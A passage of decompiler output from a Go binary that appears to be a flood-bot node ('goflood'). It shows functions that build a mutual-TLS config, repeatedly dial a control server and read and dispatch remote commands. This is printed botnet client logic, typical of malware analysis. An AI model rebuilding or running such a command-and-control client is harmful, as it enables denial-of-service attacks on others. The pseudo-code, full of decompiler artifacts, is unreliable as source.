    tag_02.str = &DAT_00000016;
    ~r0 = (crypto_tls_Config *)&DAT_00000016;
    msg_02.len = (int)extraout_RAX_02;
    msg_02.str = extraout_RDX_05;
    piVar1 = extraout_RAX_02;
    main_writeLog(tag_02,msg_02);
    c_00.data = piVar3;
    c_00.tab = (internal_abi_ITab *)~r0;
    main_releaseConn(c_00);
    time_Sleep(15000000000);
    puVar2 = extraout_RDX_06;
  } while( true );
}

// ---- main.buildTLSConfig @ 006c0880 ----

void main_buildTLSConfig(crypto_tls_Config *~r0)

{
  __uint8 ~r0_00;
  __interface___ a;
  __uint8 pemCerts;
  __interface___ a_00;
  crypto_tls_Certificate ~r0_01;
  char extraout_AL;
  int extraout_RAX;
  undefined8 extraout_RAX_00;
  int extraout_RAX_01;
  undefined8 *extraout_RAX_02;
  undefined8 *extraout_RAX_03;
  crypto_tls_Config *extraout_RAX_04;
  int extraout_RAX_05;
  long extraout_RAX_06;
  undefined8 *extraout_RAX_07;
  void *dst;
  void *in_RCX;
  bool needzero;
  internal_abi_ITab *in_RDX;
  uint8 *extraout_RDX_01;
  undefined8 extraout_RDX_03;
  internal_abi_ITab *extraout_RDX_04;
  internal_abi_Type *in_RSI;
  int iVar1;
  undefined1 *~r0_02;
  undefined8 uVar2;
  internal_abi_Type *typ;
  internal_abi_ITab *in_R8;
  void *in_R9;
  undefined8 *in_R11;
  long unaff_R14;
  string name;
  string format;
  string tag;
  string certFile;
  string format_00;
  string tag_00;
  string tag_01;
  error ~r1;
  string ~r0_03;
  string msg;
  string keyFile;
  string ~r0_04;
  string msg_00;
  string msg_01;
  error ~r1_00;
  undefined8 in_stack_fffffffffffffe20;
  undefined8 in_stack_fffffffffffffe28;
  int in_stack_fffffffffffffe30;
  undefined8 in_stack_fffffffffffffe38;
  undefined8 in_stack_fffffffffffffe40;
  undefined8 in_stack_fffffffffffffe48;
  undefined8 in_stack_fffffffffffffe50;
  undefined8 in_stack_fffffffffffffe58;
  undefined8 in_stack_fffffffffffffe60;
  undefined8 in_stack_fffffffffffffe68;
  undefined8 in_stack_fffffffffffffe70;
  undefined8 in_stack_fffffffffffffe78;
  undefined8 in_stack_fffffffffffffe80;
  undefined8 in_stack_fffffffffffffe88;
  crypto_x509_Certificate *in_stack_fffffffffffffe90;
  undefined1 local_160 [24];
  int caPEM_len;
  int caPEM_cap;
  undefined8 *local_138;
  undefined8 local_130;
  undefined8 uStack_128;
  int local_120;
  undefined8 uStack_118;
  undefined8 local_110;
  undefined8 uStack_108;
  undefined8 local_100;
  undefined8 uStack_f8;
  undefined8 local_f0;
  undefined8 uStack_e8;
  undefined8 local_e0;
  undefined8 uStack_d8;
  undefined8 local_d0;
  undefined8 uStack_c8;
  crypto_x509_Certificate *pcStack_c0;
  uint8 *caPEM_ptr;
  undefined8 *local_b0;
  long local_a8;
  int local_a0;
  undefined8 local_98;
  uint8 local_90 [120];
  crypto_tls_Config *local_18;
  undefined8 uStack_10;
  uint8 *extraout_RDX;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_02;
  
  while (local_160 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX_04;
  }
  ~r0_02 = &stack0xfffffffffffffe20;
  ~r0_00.len = in_stack_fffffffffffffe28;
  ~r0_00.array = (uint8 *)in_stack_fffffffffffffe20;
  ~r0_00.cap = in_stack_fffffffffffffe30;
  name.len = (int)in_RSI;
  name.str = (uint8 *)~r0;
  ~r1.data = in_RCX;
  ~r1.tab = in_RDX;
  os_ReadFile(name,~r0_00,~r1);
  if (~r0 != (crypto_tls_Config *)0x0) {
    if (~r0 != (crypto_tls_Config *)0x0) {
      ~r0 = (crypto_tls_Config *)(~r0->Rand).data;
    }
    a.len = in_stack_fffffffffffffe28;
    a.array = (interface___ *)in_stack_fffffffffffffe20;
    a.cap = in_stack_fffffffffffffe30;
    format.len = 1;
    format.str = &DAT_00000001;
    iVar1 = 1;
    ~r0_03.len = (int)&local_18;
    ~r0_03.str = extraout_RDX;
    local_18 = ~r0;
    fmt_Sprintf(format,a,~r0_03);
    tag.len = iVar1;
    tag.str = (uint8 *)0x17;
    msg.len = extraout_RAX;
    msg.str = extraout_RDX_00;
    main_writeLog(tag,msg);
    return;
  }
  caPEM_len = 0xc;
  caPEM_cap = (int)in_RCX;
  runtime_makemap_small((internal_runtime_maps_Map *)0x0);
  local_98 = extraout_RAX_00;
  runtime_makemap_small((internal_runtime_maps_Map *)~r0);
  local_a0 = extraout_RAX_01;
  runtime_mallocgcSmallScanNoHeaderSC5((uintptr)~r0,in_RSI,needzero,&DAT_00000001);
  local_138 = extraout_RAX_02;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = local_98;
    in_R11[1] = local_a0;
    local_138 = extraout_RAX_03;
  }
  *local_138 = local_98;
  local_138[4] = local_a0;
  pemCerts.len = in_stack_fffffffffffffe28;
  pemCerts.array = (uint8 *)in_stack_fffffffffffffe20;
  pemCerts.cap = in_stack_fffffffffffffe30;
  crypto_x509___CertPool__AppendCertsFromPEM
            ((crypto_x509_CertPool *)caPEM_cap,pemCerts,SUB81(local_a0,0));
  if (extraout_AL == '\0') {
    tag_01.len = local_a0;
    tag_01.str = &DAT_00000014;
    msg_01.len = (int)
                 "ca cert parse failedbad challenge prefixgoflood-node.serviceunknown PSK identitycertificate requiredbad encapsulated keyinitSessionTicketExthttplaxcontentlengthunknown address typecipher_suites kdf_idserver\'s certificatex509usefallbackrootsgetCert can\'t be nilinvalid UTF-8 stringx509: malformed spkiinvalid DNS responseunexpected network: floating point errorGC sweep terminationResetDebugLog (test)chan send (nil chan)flushing proc cachesSIGALRM: alarm clockSIGTERM: termination__vdso_clock_gettimeclose of nil channelinconsistent lockedmnotetsleep not on g0bad system page size to unallocated span/gc/scan/stack:bytes/gc/scan/total:bytes/gc/heap/frees:bytes/gc/gomemlimit:bytesp mcache not flushed markroot jobs done\npacer: assist ratio=workbuf is not emptybad use of bucket.mpbad use of bucket.bpruntime: double waitpreempt off reason: \" set to old value \"forcegc: phase errorgopark: bad g statusgo of nil func valueselectgo: bad wakeupsemaRoot rotateRightreflect.makeFuncStubtrace: out of memorywirep: already in gotime: invalid number/usr/share/zoneinfo/invalid write resultunsupported suite IDinvalid integer typejson: Unmarshal(nil)json: Unmarshal(nil json: error calling peer_allowed_to_sendnumber has no digitsbad karatsuba lengthzlib: invalid headerwindow size exceededsha3: Sum after Readmissing IPv6 addressunexpected characterreflect.Value.SetIntheader line too longunsupported KDF %04xasn1: syntax error: invalid request codebad font file formatconnection timed outis a named type filekey has been revokedstopped (tty output)urgent I/O condition37252902984619140625starting node processmalformed command: %sdecompression failureunsupported extensionbufio: negative countunknown address type command not supportedtls: KeyLogWriter: %wMLDSA44MLDSA65MLDSA87cipher_suites aead_idinvalid NumericStringinvalid ASN.1 elementinvalid ASN.1 integerinvalid ASN.1 BOOLEANx509: invalid versionunsupported operationreflect.Value.Complexsingle-request-reopenparsenetlinkrouteattrexec: already startednegative shift amountdataindependenttimingsystem..." /* TRUNCATED STRING LITERAL */
    ;
    msg_01.str = extraout_RDX_01;
    main_writeLog(tag_01,msg_01);
    return;
  }
  typ = (internal_abi_Type *)&DAT_00000010;
  ~r0_01.Certificate.len = in_stack_fffffffffffffe28;
  ~r0_01.Certificate.array = (__uint8 *)in_stack_fffffffffffffe20;
  ~r0_01.Certificate.cap = in_stack_fffffffffffffe30;
  ~r0_01.PrivateKey._type = (internal_abi_Type *)in_stack_fffffffffffffe38;
  ~r0_01.PrivateKey.data = (void *)in_stack_fffffffffffffe40;
  ~r0_01.SupportedSignatureAlgorithms.array =
       (crypto_tls_SignatureScheme *)in_stack_fffffffffffffe48;
  ~r0_01.SupportedSignatureAlgorithms.len = in_stack_fffffffffffffe50;
  ~r0_01.SupportedSignatureAlgorithms.cap = in_stack_fffffffffffffe58;
  ~r0_01.OCSPStaple.array = (uint8 *)in_stack_fffffffffffffe60;
  ~r0_01.OCSPStaple.len = in_stack_fffffffffffffe68;
  ~r0_01.OCSPStaple.cap = in_stack_fffffffffffffe70;
  ~r0_01.SignedCertificateTimestamps.array = (__uint8 *)in_stack_fffffffffffffe78;
  ~r0_01.SignedCertificateTimestamps.len = in_stack_fffffffffffffe80;
  ~r0_01.SignedCertificateTimestamps.cap = in_stack_fffffffffffffe88;
  ~r0_01.Leaf = in_stack_fffffffffffffe90;
  certFile.len = local_a0;
  certFile.str = &DAT_00000010;
  keyFile.len = (int)
                "certs/client.keynonce decode: %vbad duration: %sGF_LOOP_DELAY_MSno renegotiationSignatureScheme(bad cipher suitecheckSessionExts0123456789ABCDEFinvalid host: %whttpcookiemaxnumhost unreachabletls: certificatelen out of range0123456789abcdefdataEncipherment/etc/resolv.confhostLookupOrder=non-IPv4 addressnon-IPv6 addressunknown network no colon on lineexec: no commandinteger overflowdecoratemappingsgcshrinkstackofftracefpunwindoffGC scavenge waitGC worker (idle)page trace flushselect (durable)SIGNONE: no trap__vdso_getrandomheap reservation/gc/gogc:percent, not a functiongc: unswept span KiB work (bg),  mheap.sweepgen=runtime: nelems=workbuf is emptymSpanList.removemSpanList.insertbad special kindpage alloc indexbad summary dataruntime: addr = runtime: base = runtime: head =  already; errno=\nruntime stack:\ninvalid g statusGOTRACEBACK=nonebad g transitionschedule: in cgoreflect mismatch untyped locals missing stackmapbad symbol tablenon-Go function\npointerless type not in ranges:\ngetrandom statessigaction failedtime: bad [0-9]*cryptocustomrandavx512vpclmulqdqcontext canceledGo struct field ChaCha20Poly1305binary.BigEndiandivision by zeroBLOCK_TYPE_TREESEXUBERANT_NIBBLENEEDS_MORE_INPUTCRC check failed: value of type Content-Languagecontent-encodingGODEBUG: value \"invalid key sizeTLSv1.3-SHA2-256TLSv1.2-SHA2-256length too largeinvalid argumentinvalid exchangeobject is remotemessage too longno route to hostremote I/O errorstopped (signal)2384185791015625invalid bit sizeinvalid dns nameRCodeFormatErrorunpacking headerallowmultiplevcscontent-languagecontent-locationwww-authenticate HTTP/1.1\r\nHost: proxy CONNECT: %s%s -> %s:%s (%ds)/proc/self/statusRandomized-NoALPNdecryption failedhandshake failureillegal parametermissing extensionunrecognized nameurlmaxqueryparamsTransfer-EncodingIf-Modified-Sincemessage too large/etc/ssl/cert.peminvalid BMPStringinvalid IA5String0123456789ABCDEFX0123456789abcdefxreflect.Value.Intpidfd_send_signal\nos/exec.Command(exec: killing Cmdexec: not startedcontainermaxprocsgoroutine profileAllThr..." /* TRUNCATED STRING LITERAL */
  ;
  keyFile.str = local_90;
  ~r1_00.data = in_R9;
  ~r1_00.tab = in_R8;
  crypto_tls_LoadX509KeyPair(certFile,keyFile,~r0_01,~r1_00);
  if (extraout_RAX_04 == (crypto_tls_Config *)0x0) {
    local_130 = in_stack_fffffffffffffe20;
    uStack_128 = in_stack_fffffffffffffe28;
    local_120 = in_stack_fffffffffffffe30;
    uStack_118 = in_stack_fffffffffffffe38;
    local_110 = in_stack_fffffffffffffe40;
    uStack_108 = in_stack_fffffffffffffe48;
    local_100 = in_stack_fffffffffffffe50;
    uStack_f8 = in_stack_fffffffffffffe58;
    local_f0 = in_stack_fffffffffffffe60;
    uStack_e8 = in_stack_fffffffffffffe68;
    local_e0 = in_stack_fffffffffffffe70;
    uStack_d8 = in_stack_fffffffffffffe78;
    local_d0 = in_stack_fffffffffffffe80;
    uStack_c8 = in_stack_fffffffffffffe88;
    pcStack_c0 = in_stack_fffffffffffffe90;
    runtime_newobject(typ,&stack0xfffffffffffffe20);
    local_a8 = extraout_RAX_06;
    runtime_newobject(typ,~r0_02);
    local_b0 = extraout_RAX_07;
    if (runtime_writeBarrier._0_4_ != 0) {
      uVar2 = *(undefined8 *)(local_a8 + 0x18);
      runtime_gcWriteBarrier4();
      *in_R11 = dst;
      in_R11[1] = uVar2;
      in_R11[2] = local_138;
      in_R11[3] = extraout_RDX_03;
      runtime_wbMove((internal_abi_Type *)&DAT_00a76d60,dst,&local_130);
    }
    *local_b0 = local_130;
    local_b0[1] = uStack_128;
    local_b0[2] = local_120;
    local_b0[3] = uStack_118;
    local_b0[4] = local_110;
    local_b0[5] = uStack_108;
    local_b0[6] = local_100;
    local_b0[7] = uStack_f8;
    local_b0[8] = local_f0;
    local_b0[9] = uStack_e8;
    local_b0[10] = local_e0;
    local_b0[0xb] = uStack_d8;
    local_b0[0xc] = local_d0;
    local_b0[0xd] = uStack_c8;
    local_b0[0xd] = uStack_c8;
    local_b0[0xe] = pcStack_c0;
    *(undefined8 *)(local_a8 + 0x20) = 1;
    *(undefined8 *)(local_a8 + 0x28) = 1;
    *(undefined8 **)(local_a8 + 0x18) = local_b0;
    *(undefined8 **)(local_a8 + 0x60) = local_138;
    *(undefined1 *)(local_a8 + 0xa0) = 1;
    *(undefined2 *)(local_a8 + 0x108) = 0x303;
    return;
  }
  local_18 = extraout_RAX_04;
  if (extraout_RAX_04 != (crypto_tls_Config *)0x0) {
    local_18 = (crypto_tls_Config *)(extraout_RAX_04->Rand).data;
  }
  uStack_10 = 0x10;
  a_00.len = in_stack_fffffffffffffe28;
  a_00.array = (interface___ *)in_stack_fffffffffffffe20;
  a_00.cap = in_stack_fffffffffffffe30;
  format_00.len = 1;
  format_00.str = &DAT_00000001;
  iVar1 = 1;
  ~r0_04.len = (int)&local_18;
  ~r0_04.str = local_90;
  fmt_Sprintf(format_00,a_00,~r0_04);
  tag_00.len = iVar1;
  tag_00.str = (uint8 *)0x17;
  msg_00.len = extraout_RAX_05;
  msg_00.str = extraout_RDX_02;
  main_writeLog(tag_00,msg_00);
  return;
}

// ---- main.dialServer @ 006c0c80 ----
void main_dialServer(crypto_tls_Config *tc,net_Conn ~r0,error ~r1)

{
  __interface___ a;
  __interface___ a_00;
  int in_RAX;
  int extraout_RAX;
  int extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  long lVar1;
  uint8 *puVar2;
  void *x;
  void *extraout_RDX_00;
  uint8 *extraout_RDX_01;
  void *extraout_RDX_05;
  internal_abi_Type *typ;
  int iVar3;
  crypto_tls_Config *config;
  crypto_tls_Conn *in_R9;
  long unaff_R14;
  string format;
  string tag;
  string val;
  string format_00;
  string tag_00;
  string network;
  string ~r0_00;
  string msg;
  string ~r0_01;
  string msg_00;
  string addr;
  int iStack0000000000000008;
  error in_stack_ffffffffffffff88;
  int in_stack_ffffffffffffff98;
  undefined8 local_48;
  uint8 *puStack_40;
  undefined8 *local_38 [2];
  undefined *local_28;
  undefined *local_18;
  undefined *puStack_10;
  uint8 *extraout_RDX;
  uint8 *extraout_RDX_02;
  uint8 *extraout_RDX_03;
  uint8 *extraout_RDX_04;
  
  config = (crypto_tls_Config *)~r1.data;
  x = ~r0.data;
  typ = (internal_abi_Type *)~r0.tab;
  iStack0000000000000008 = in_RAX;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    x = extraout_RDX_05;
  }
  for (lVar1 = 1; lVar1 < 6; lVar1 = lVar1 + 1) {
    val.len = (int)typ;
    val.str = (uint8 *)tc;
    runtime_convTstring(val,x);
    local_38[0] = &DAT_00a493a8;
    runtime_convT64((uint64)tc,typ);
    local_28 = &DAT_00a495e8;
    local_18 = &DAT_00a495e8;
    puStack_10 = &DAT_007558d8;
    a_00.cap = in_stack_ffffffffffffff98;
    a_00.array = (interface___ *)in_stack_ffffffffffffff88.tab;
    a_00.len = (int)in_stack_ffffffffffffff88.data;
    format_00.len = 3;
    format_00.str = (uint8 *)0x3;
    iVar3 = 3;
    ~r0_01.len = (int)local_38;
    ~r0_01.str = extraout_RDX_01;
    fmt_Sprintf(format_00,a_00,~r0_01);
    tag_00.len = iVar3;
    tag_00.str = (uint8 *)0xf;
    msg_00.len = extraout_RAX_00;
    msg_00.str = extraout_RDX_02;
    main_writeLog(tag_00,msg_00);
    network.len = iStack0000000000000008;
    network.str = (uint8 *)main_serverAddr.len;
    addr.len = (int)main_serverAddr.str;
    addr.str = extraout_RDX_03;
    puVar2 = main_serverAddr.str;
    crypto_tls_Dial(network,addr,config,in_R9,in_stack_ffffffffffffff88);
    local_48 = _DAT_0000000b;
    a.cap = in_stack_ffffffffffffff98;
    a.array = (interface___ *)in_stack_ffffffffffffff88.tab;
    a.len = (int)in_stack_ffffffffffffff88.data;
    format.len = 1;
    format.str = &DAT_00000001;
    typ = (internal_abi_Type *)&DAT_00000001;
    ~r0_00.len = (int)&local_48;
    ~r0_00.str = extraout_RDX_04;
    puStack_40 = puVar2;
    fmt_Sprintf(format,a,~r0_00);
    tag.len = (int)typ;
    tag.str = (uint8 *)0xf;
    tc = (crypto_tls_Config *)0xf;
    msg.len = extraout_RAX;
    msg.str = extraout_RDX;
    main_writeLog(tag,msg);
    time_Sleep(15000000000);
    x = extraout_RDX_00;
  }
  runtime_mallocgcSmallScanNoHeaderSC2((uintptr)tc,typ,SUB81(x,0),&DAT_00000001);
  extraout_RAX_01[1] = 0x17;
  *extraout_RAX_01 = &DAT_0073c6a4;
  return;
}

// ---- main.runSession @ 006c0e60 ----

void main_runSession(net_Conn c,error ~r0)

{
  int iVar1;
  internal_abi_ITab *in_RAX;
  long extraout_RAX;
  long extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  undefined1 *extraout_RAX_02;
  runtime_funcval *extraout_RAX_03;
  runtime_funcval *extraout_RAX_04;
  runtime_funcval *fn;
  internal_abi_Type *extraout_RAX_05;
  long extraout_RAX_06;
  undefined8 *extraout_RAX_07;
  internal_abi_ITab *extraout_RAX_08;
  internal_abi_Type *piVar2;
  internal_abi_ITab *piVar3;
  undefined **rd;
  internal_abi_ITab *extraout_RDX;
  void *extraout_RDX_00;
  uint8 *extraout_RDX_01;
  uint8 *puVar4;
  long lVar5;
  internal_abi_ITab *extraout_RDX_04;
  int new;
  internal_abi_Type *unaff_RBX;
  void *pvVar6;
  internal_abi_Type *piVar7;
  internal_abi_Type *piVar8;
  internal_abi_ITab *in_R8;
  internal_abi_Type *in_R9;
  uintptr *in_R11;
  long unaff_R14;
  bool bVar10;
  string tag;
  net_Conn c_00;
  string format;
  string s;
  net_Conn ~p0;
  string format_00;
  string msg;
  error ~r0_00;
  string ~r0_01;
  string ~r0_02;
  string raw;
  error ~r0_03;
  error ~r1;
  error ~r0_04;
  internal_abi_ITab *piStack0000000000000008;
  internal_abi_Type *piStack0000000000000010;
  __interface___ in_stack_fffffffffffffec0;
  error ~r0_local;
  uint8 *rd_data;
  internal_abi_Type *local_e8;
  internal_abi_MapType *piStack_e0;
  long local_d8;
  internal_abi_Type *piStack_d0;
  bufio_Reader local_c8;
  internal_abi_Type local_70;
  undefined8 uStack_28;
  undefined8 uStack_20;
  internal_abi_Type *local_18;
  undefined **local_10;
  bool needzero;
  bool needzero_00;
  internal_abi_ITab *extraout_RDX_02;
  uint8 *extraout_RDX_03;
  internal_abi_MapType *typ;
  uintptr uVar9;
  
  piVar3 = ~r0.tab;
  pvVar6 = c.data;
  piStack0000000000000008 = in_RAX;
  piStack0000000000000010 = unaff_RBX;
  while (&local_c8.buf.len <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    piVar3 = extraout_RDX_04;
  }
  tag.len = (int)pvVar6;
  tag.str = &DAT_0000000e;
  typ = (internal_abi_MapType *)&DAT_0000000e;
  msg.len = (int)
            "session openedreply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers + GC worker initruntime: full=runtime: want=scan: class L MB; allocated allspans arrayscavenge indexno deferreturnbad restart PC, called from\n-thread limit\nstopm spinningruntime: p id  nmidlelocked= needspinning= schedticks=[ randinit twicestore64 failedsemaRoot queuebad allocCountbad span statestack overflow untyped args  out of range no module data in goroutine runtime: goid=invalid syntax: extra text: zero parameterunexpected EOF.WithDeadline(Raw Public Keyexplicit_primeexplicit_char2BLOCK_LENGTH_2BLOCK_LENGTH_1unknown dsbyteunsafe.Pointer on zero Valueunknown methodAccept-CharsetDkim-Signaturecontent-lengthREQUEST_METHODMLKEM1024-P384data truncatedno such deviceis a directorytext file busyfile too largetoo many linkslevel 3 haltedlevel 2 haltedprotocol errortoo many userswindow changed1907348632812595367431640625RCodeNameErrorResourceHeaderunreachable:  malformed filesyscall failedcrypto/fips140mime/multipartasynctimerchansurrogate pairunknown optionaccept-charsetdial %s (%d/%d)dial failed: %vrecord overflowbad certificatePKCS1WithSHA256PKCS1WithSHA384PKCS1WithSHA512ClientAuthType(unknown versionclient finishedserver finishedurlstrictcolonsunexpected typebad trailer keyAccept-Encodingtlsdemote256eccextensions typeextensions datax509usepolicieskeyEnciphermentmissing addressunknown networknot a directorycopy_file_rangecomputeMaxProcsupdateMaxProcsGallocmRInternalGC (fractional)write heap dumpasyncpreemptoffcheckfinalizerstracebacklabelsforce gc (idle)sync.Mutex.Lockruntime.Goschedmalloc deadlockruntime error: scan missed a gmisaligned maskruntime: min = runtim..." /* TRUNCATED STRING LITERAL */
  ;
  msg.str = (uint8 *)piVar3;
  main_writeLog(tag,msg);
  piVar8 = piStack0000000000000010;
  local_10 = &PTR_main_runSession_deferwrap1_00a8f1b8;
  local_18 = (internal_abi_Type *)piStack0000000000000008;
  if (piStack0000000000000008 != (internal_abi_ITab *)0x0) {
    typ = *(internal_abi_MapType **)main__typeAssert_1;
    piVar3 = (internal_abi_ITab *)(ulong)piStack0000000000000008->Hash;
    do {
      in_R8 = piVar3;
      lVar5 = ((ulong)in_R8 & (ulong)typ) * 0x10;
      in_R9 = *(internal_abi_Type **)(main__typeAssert_1 + lVar5 + 8);
      if (in_R9 == piStack0000000000000008->Type) {
        local_18 = *(internal_abi_Type **)(main__typeAssert_1 + lVar5 + 0x10);
        goto code_r0x006c0f06;
      }
      piVar3 = (internal_abi_ITab *)((long)&in_R8->Inter + 1);
    } while (in_R9 != (internal_abi_Type *)0x0);
    runtime_typeAssert((internal_abi_TypeAssert *)typ,(internal_abi_Type *)main__typeAssert_1,piVar3
                      );
    local_18 = (internal_abi_Type *)extraout_RAX_08;
  }
code_r0x006c0f06:
  if ((local_18 != (internal_abi_Type *)&PTR_DAT_00a8b788) ||
     (rd = &PTR_DAT_00a8b788, piVar2 = piVar8, piVar7 = (internal_abi_Type *)&PTR_DAT_00a8b788,
     (long)piVar8->PtrBytes < 0x1000)) {
    runtime_makeslice(&typ->Type,0xa8b788,(int)&local_70,(void *)0x1000);
    rd = (undefined **)&local_c8;
    local_c8.buf.len = 0x1000;
    local_c8.buf.cap = 0x1000;
    local_c8.rd.tab = (internal_abi_ITab *)local_18;
    local_c8.rd.data = piVar8;
    local_c8.lastByte = -1;
    local_c8.lastRuneSize = -1;
    piVar2 = &local_70;
    local_70.PtrBytes = 0x1000;
    local_70.Hash = 0x1000;
    local_70.TFlag = 0;
    local_70.Align_ = 0;
    local_70.FieldAlign_ = 0;
    local_70.Kind_ = 0;
    local_70.Equal = (func_unsafe_Pointer__unsafe_Pointer__bool **)local_18;
    local_70.GCData = (uint8 *)piVar8;
    uStack_28 = 0xffffffffffffffff;
    uStack_20 = 0xffffffffffffffff;
    piVar7 = piVar8;
  }
  piVar8 = piStack0000000000000010;
  c_00.data = piVar7;
  c_00.tab = (internal_abi_ITab *)typ;
  ~r0_04.data = in_R8;
  ~r0_04.tab = (internal_abi_ITab *)piVar2;
  main_handshake(c_00,(bufio_Reader *)rd,~r0_04);
  if (extraout_RAX == 0) {
    piVar8 = (internal_abi_Type *)&DAT_00000001;
    LOCK();
    bVar10 = main_poolMu.mu.state == 0;
    if (bVar10) {
      main_poolMu.mu.state = 1;
    }
    UNLOCK();
    pvVar6 = (void *)CONCAT71(0xb237,bVar10);
    if (!bVar10) {
      internal_sync___Mutex__lockSlow(&main_poolMu.mu);
      pvVar6 = extraout_RDX_00;
    }
    runtime_mapassign(typ,(internal_runtime_maps_Map *)piVar8,pvVar6,&stack0x00000008);
    *extraout_RAX_02 = 1;
    LOCK();
    iVar1 = main_poolMu.mu.state + -1;
    UNLOCK();
    new = main_poolMu.mu.state + -1;
    main_poolMu.mu.state = iVar1;
    if (new != 0) {
      internal_sync___Mutex__unlockSlow(&main_poolMu.mu,new);
    }
    piVar3 = piStack0000000000000008;
    local_18 = piStack0000000000000010;
    runtime_mallocgcSmallScanNoHeaderSC3
              ((uintptr)typ,piVar8,SUB81(piStack0000000000000010,0),&DAT_00000001);
    extraout_RAX_03->fn = (uintptr)main_runSession_gowrap2;
    extraout_RAX_03[1].fn = (uintptr)piVar3;
    fn = extraout_RAX_03;
    if (runtime_writeBarrier._0_4_ != 0) {
      runtime_gcWriteBarrier1();
      *in_R11 = (uintptr)local_18;
      fn = extraout_RAX_04;
    }
    fn[2].fn = (uintptr)local_18;
    piVar2 = local_18;
    runtime_newproc(fn);
    puVar4 = extraout_RDX_01;
    while( true ) {
      ~r0_01.len = (int)piVar2;
      ~r0_01.str = puVar4;
      ~r1.data = in_R9;
      ~r1.tab = in_R8;
      bufio___Reader__ReadString((bufio_Reader *)typ,(uint8)piVar8,~r0_01,~r1);
      if (piVar2 != (internal_abi_Type *)0x0) break;
      s.len = (int)piVar8;
      s.str = (uint8 *)typ;
      ~r0_02.len = 0;
      ~r0_02.str = (uint8 *)extraout_RDX_02;
      strings_TrimSpace(s,~r0_02);
      ~p0.data = piStack0000000000000010;
      ~p0.tab = (internal_abi_ITab *)&DAT_0000000a;
      typ = (internal_abi_MapType *)&DAT_0000000a;
      raw.len = (int)extraout_RAX_05;
      raw.str = (uint8 *)piStack0000000000000008;
      piVar2 = extraout_RAX_05;
      piVar8 = piStack0000000000000010;
      main_dispatchCommand(~p0,raw);
      puVar4 = extraout_RDX_03;
    }
    if (piVar2 != (internal_abi_Type *)0x0) {
      piVar2 = (internal_abi_Type *)piVar2->PtrBytes;
    }
    format_00.len = 1;
    format_00.str = &DAT_00000001;
    piVar8 = (internal_abi_Type *)&DAT_00000001;
    uVar9 = 1;
    ~r0_03.data = &local_e8;
    ~r0_03.tab = extraout_RDX_02;
    local_e8 = piVar2;
    piStack_e0 = typ;
    fmt_errorf(format_00,in_stack_fffffffffffffec0,~r0_03);
    if (extraout_RAX_06 == 0) {
      runtime_mallocgcSmallScanNoHeaderSC2(uVar9,piVar8,needzero_00,&DAT_00000001);
      extraout_RAX_07[1] = 8;
      *extraout_RAX_07 =
           "read: %vrecv: %shttp/1.1CurveID(finishedspdy/3.1NO_PROXYno_proxyhijackedLocationno-cachetlsmlkemSHA1-RSADSA-SHA1DNS nameGoStringnetedns0[::1]:53invalid address raw-readsendfilereadfromunixgramsignal: readlinkscavengepollDescsynctesttraceBufdeadlockraceFinipanicnilcgocheckrunnable is not  pointer, errno=BAD RANK status unknown(trigger= npages= nalloc= nfreed=) errno=[signal  newval= mcount= bytes, \n-----\n\n stack=[ minLC=  maxpc=  packed= -> ptr=\tstack=[ minutes status= etypes ParseIntstrconv.parsing nil PoolThursdaySaturdayFebruaryNovemberDecember%!Month(MD5+SHA1SHA3-224SHA3-256SHA3-384SHA3-512avx512cdavx512eravx512pfavx512vlavx512bwavx512dqexporterECDH PCTcert_req1609Dot2ReservedNO_ERRORDISTANCECL_SPACERESERVEDbrotli: offsets:Receivedreadbuf:CTR_DRBGSHA2-2562.5.4.102.5.4.112.5.4.17no anode/uid_map/gid_map48828125infinityClassANYQuestionoverflownet/httpgo/buildx509sha1tlskyberSHA2-512Infinityif-matchif-rangelocation#fips140GF_SERVERMemTotal:wiresharksystemctlQQBrowser%s %x %x\nHandshake%s %q: %sempty urlsucceededML-DSA-44ML-DSA-65ML-DSA-87MLKEM1024config_idKeyUsage(files,dnsdns,filesipv6-icmpattempts:fork/execcontinued#execwait/dev/nulltimerSendpollCachetypelinksprofBlockstackpoolhchanLeafwbufSpansxRegAllocspanSPMCsGC (idle)mSpanDeadinittracescavtracepanicwaitchan sendpreemptedcoroutinesignal 32signal 33signal 34signal 35signal 36signal 37signal 38signal 39signal 40signal 41signal 42signal 43signal 44signal 45signal 46signal 47signal 48signal 49signal 50signal 51signal 52signal 53signal 54signal 55signal 56signal 57signal 58signal 59signal 60signal 61signal 62signal 63signal 64copystackLINUX_2.6interfacefinalizer ms cpu,  (forced) wbuf1.n= wbuf2.n= s.limit= s.state= B work ( B exp.)  marked   unmarked in use)\n, size = bad prune, tail = newosprocrecover:  not in [ , goid= ctxt != 0, oldval=, newval= threads=: status= blocked= lockedg=atomicor8 runtime= sigcode= m->curg=(unknown)total < 0traceback (leaked)(durable)} stack=[ gp.goid= lockedm=ParseUintWednesdaySeptemberlocaltimed.nx != 0pclmulqdqinfo_hashin number of t..." /* TRUNCATED STRING LITERAL */
      ;
    }
    main_runSession_deferwrap1();
    return;
  }
  local_d8 = extraout_RAX;
  if (extraout_RAX != 0) {
    local_d8 = *(long *)(extraout_RAX + 8);
  }
  piStack_d0 = piVar8;
  format.len = 1;
  format.str = &DAT_00000001;
  piVar8 = (internal_abi_Type *)&DAT_00000001;
  uVar9 = 1;
  ~r0_00.data = &local_d8;
  ~r0_00.tab = extraout_RDX;
  fmt_errorf(format,in_stack_fffffffffffffec0,~r0_00);
  if (extraout_RAX_00 == 0) {
    runtime_mallocgcSmallScanNoHeaderSC2(uVar9,piVar8,needzero,&DAT_00000001);
    extraout_RAX_01[1] = 0xd;
    *extraout_RAX_01 =
